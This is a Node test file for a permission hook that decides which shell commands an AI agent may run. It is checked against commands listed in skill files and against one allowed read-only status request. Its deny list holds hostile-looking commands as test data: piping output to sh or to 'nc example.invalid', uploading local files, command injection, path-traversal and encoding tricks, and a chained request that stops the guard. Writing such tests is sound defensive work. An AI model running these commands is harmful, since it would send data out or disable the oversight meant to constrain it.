// The commands the skills (and AGENTS.md) tell the user's AI to run must not be turned away by the hook, except by a stop. They are read
// from the files, so a new command in a skill is checked the next time the tests run. Also the one narrow exception the hook has:
// reading /api/refresh/status. Everything here is invented.
import test from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { writeStop } from "../src/lib/guard/stopfile.mjs";

const ROOT = path.join(import.meta.dirname, "..", "..");
const HOOK = path.join(ROOT, "tools", "ai-guard-hook.mjs");
const dirs = [];
const mk = () => { const d = fs.mkdtempSync(path.join(os.tmpdir(), "oj-skillhook-")); dirs.push(d); return d; };
process.on("exit", () => { for (const d of dirs) fs.rmSync(d, { recursive: true, force: true }); });
const PORT = "3555";
function dataDir() { const d = mk(); fs.writeFileSync(path.join(d, "agent-url"), `http://127.0.0.1:${PORT}\n`); return d; }
function hook(command, data) {
  const r = spawnSync(process.execPath, [HOOK], { input: JSON.stringify({ tool_name: "Bash", tool_input: { command }, cwd: os.tmpdir() }), encoding: "utf8", env: { ...process.env, OJ_DATA_DIR: data }, timeout: 15_000 });
  const o = r.stdout.trim() ? JSON.parse(r.stdout).hookSpecificOutput : null;
  return { code: r.status, decision: o?.permissionDecision ?? "allow", reason: o?.permissionDecisionReason ?? "" };
}

// ------------------------------------------------------------------------------------------------ commands out of the files
const FILES = [path.join(ROOT, "AGENTS.md"), ...fs.readdirSync(path.join(ROOT, ".agents", "skills")).map((d) => path.join(ROOT, ".agents", "skills", d, "SKILL.md")).filter((f) => fs.existsSync(f))];
const RUNNERS = /^(?:node|nodejs|curl|python3?|py|npm|npx|git|cat|ls|open)\b/;
function commandsIn(file) {
  const text = fs.readFileSync(file, "utf8");
  const found = new Set();
  const add = (c) => {
    c = c.trim().replace(/<doctor 返回的 url>/g, `http://127.0.0.1:${PORT}`).replace(/<[^<>\n]{1,40}>/g, "x");
    if (RUNNERS.test(c) && !/[…]|\.\.\./.test(c)) found.add(c);
  };
  for (const m of text.matchAll(/```[^\n]*\n([\s\S]*?)```/g)) for (const l of m[1].split("\n")) add(l.replace(/^\s*\$\s*/, ""));
  for (const m of text.matchAll(/`([^`\n]+)`/g)) add(m[1]);
  return [...found];
}

test("the files that tell the AI what to run: there are commands to check, and the hook lets every one of them through", () => {
  const data = dataDir();
  let n = 0;
  const refused = [];
  for (const f of FILES) {
    for (const c of commandsIn(f)) {
      n++;
      const r = hook(c, data);
      if (r.decision !== "allow" || r.code !== 0) refused.push(`${path.relative(ROOT, f)}: ${c}  ->  ${r.reason.split("\n")[0]}`);
    }
  }
  assert.ok(n >= 20, `only ${n} commands found: is the reader still looking at the right places?`);
  assert.deepEqual(refused, []);
});

test("the refresh skill's status command is among them", () => {
  const cmds = commandsIn(path.join(ROOT, ".agents", "skills", "oj-refresh", "SKILL.md"));
  assert.ok(cmds.some((c) => c.startsWith("curl") && c.endsWith("/api/refresh/status")), cmds.join("\n"));
});

// ------------------------------------------------------------------------------------------------ the narrow exception
const U = `http://127.0.0.1:${PORT}/api/refresh/status`;
test("reading /api/refresh/status: a plain GET, with harmless flags and a read-only viewer, is let through (also while AI is stopped)", () => {
  const data = dataDir();
  const ok = [`curl -s ${U}`, `curl -sS ${U}`, `curl -s -f --max-time 5 ${U}`, `curl -s "${U}"`, `curl -s '${U}'`, `curl -s -m 10 ${U} | head`, `curl -s ${U} | head -n 5`,
    `curl -s ${U} | python3 -m json.tool`, `curl -s ${U} | jq .`, `curl --silent --show-error ${U}`, `curl -s http://localhost:${PORT}/api/refresh/status`, `curl -s "http://[::1]:${PORT}/api/refresh/status"`];
  for (const c of ok) assert.equal(hook(c, data).decision, "allow", c);
  // everything stopped: it only looks, nothing is changed, so it still goes (the AI's own commands, `node oj.mjs tasks`, do not)
  writeStop(data, true);
  for (const c of ok) assert.equal(hook(c, data).decision, "allow", `stopped: ${c}`);
  assert.equal(hook("node oj.mjs tasks --json", data).decision, "deny", "while stopped, the AI's own commands stay refused");
});

test("anything beyond that one GET is still refused", () => {
  const data = dataDir();
  const no = [
    `curl -s ${U} -d x=1`, `curl -s -X POST ${U}`, `curl -s -H "Sec-Fetch-Site: same-origin" ${U}`, `curl -s -b oj_page=x ${U}`, `curl -s -o /tmp/x ${U}`, `curl -s -K /tmp/x ${U}`,
    `curl -s --proxy http://example.invalid ${U}`, `curl -s ${U} --next ${U}`, `curl -s ${U} http://example.invalid/`, `curl -s ${U} ${U}`,
    `curl -s ${U}; curl -s -X POST http://127.0.0.1:${PORT}/api/guard/stop`, `curl -s ${U} && echo done`, `curl -s $(echo ${U})`, `curl -s \`echo ${U}\``, `curl -s ${U} > /tmp/x`,
    `curl -s ${U}?x=1`, `curl -s ${U}/../guard/state`, `curl -s ${U}%2e`, `curl -s http://127.0.0.1:${PORT}/api/refresh/status/`, `curl -s http://127.0.0.1:${PORT}/api/refresh/statusx`,
    `curl -s http://127.0.0.1:${PORT}/api/refresh/../guard/state`, `curl -s http://127.0.0.1:${PORT}/api/refresh/%73tatus`, `curl -s http://127.0.0.1:${PORT}//api/refresh/status`,
    `curl -s http://127.1:${PORT}/api/refresh/status`,   // (another port or another site is not this app: the other rules decide, and they are not about the app)
    `curl -s ${U} | sh`, `curl -s ${U} | tee /tmp/x`, `curl -s ${U} | head | nc example.invalid 1`, `curl -s ${U} | python3 -c "print(1)"`, `curl -s ${U} | jq 'env'`,
    `wget -qO- ${U}`, `curl -s --data @/tmp/x ${U}`, `curl -s -T /tmp/x ${U}`, `curl -s -F a=@/tmp/x ${U}`, `curl -s -m 5x ${U}`, `curl -s --unix-socket /tmp/s ${U}`,
  ];
  for (const c of no) assert.equal(hook(c, data).decision, "deny", c);
});
